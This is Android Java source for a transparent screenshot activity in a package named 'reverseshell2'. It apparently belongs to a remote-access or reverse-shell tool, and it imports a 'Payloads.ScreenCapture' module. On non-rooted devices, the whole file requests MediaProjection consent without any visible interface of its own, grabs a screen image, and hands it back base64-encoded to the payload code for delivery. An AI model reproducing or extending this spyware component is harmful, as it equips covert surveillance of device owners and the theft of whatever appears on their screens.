package com.example.reverseshell2;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import com.example.reverseshell2.Payloads.ScreenCapture;

/**
 * Activite transparente utilisee uniquement en secours quand l'appareil n'est
 * pas root : elle affiche le dialogue de consentement systeme MediaProjection,
 * capture une image unique via ScreenCapture.captureProjection puis se ferme.
 * Aucune interface propre n'est visible (seul le dialogue systeme apparait).
 */
public class ScreenshotActivity extends Activity {
    private static final String TAG = "ScreenshotActivity";
    private static final int REQ_PROJECTION = 7331;
    private static final long CONSENT_TIMEOUT_MS = 60000L;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private boolean delivered = false;
    private boolean capturing = false;
    private long attemptId = -1L;

    private final Runnable timeout = new Runnable() {
        @Override
        public void run() {
            if (delivered || capturing) {
                return;
            }
            deliver(null, "delai consentement expire");
            finish();
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        try {
            Intent launch = getIntent();
            if (launch != null) {
                attemptId = launch.getLongExtra(ScreenCapture.EXTRA_ATTEMPT_ID, -1L);
            }
        } catch (Throwable ignored) {
        }
        // [FIX] confirme a ScreenCapture que l'activite a bien demarre (sinon
        // erreur explicite au lieu d'une capture bloquee "en cours").
        ScreenCapture.markActivityStarted(attemptId);
        if (savedInstanceState != null) {
            // Recreee (rotation/langue) : la demande en cours est perdue.
            deliver(null, "activite recreee");
            finish();
            return;
        }
        handler.postDelayed(timeout, CONSENT_TIMEOUT_MS);
        try {
            MediaProjectionManager mpm = (MediaProjectionManager)
                    getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (mpm == null) {
                deliver(null, "MediaProjection indisponible");
                finish();
                return;
            }
            startActivityForResult(mpm.createScreenCaptureIntent(), REQ_PROJECTION);
        } catch (Throwable t) {
            Log.e(TAG, "createScreenCaptureIntent error", t);
            deliver(null, "consentement impossible: " + t.getMessage());
            finish();
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode != REQ_PROJECTION) {
            return;
        }
        handler.removeCallbacks(timeout);
        if (resultCode != RESULT_OK || data == null) {
            deliver(null, "consentement refuse");
            finish();
            return;
        }
        capturing = true;
        final int code = resultCode;
        final Intent resultData = data;
        final Context app = getApplicationContext();
        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                final String[] out = ScreenCapture.captureProjection(app, code, resultData);
                handler.post(new Runnable() {
                    @Override
                    public void run() {
                        if (out[0] != null && !out[0].isEmpty()) {
                            deliver(out[0], null);
                        } else {
                            deliver(null, out[1] == null ? "capture echouee" : out[1]);
                        }
                        finish();
                    }
                });
            }
        }, "screenshot-proj");
        worker.setDaemon(true);
        worker.start();
    }

    private void deliver(String base64, String error) {
        if (delivered) {
            return;
        }
        delivered = true;
        ScreenCapture.completeFromActivity(attemptId, base64, error);
    }

    @Override
    protected void onDestroy() {
        handler.removeCallbacks(timeout);
        if (!delivered) {
            deliver(null, "capture annulee");
        }
        super.onDestroy();
    }
}
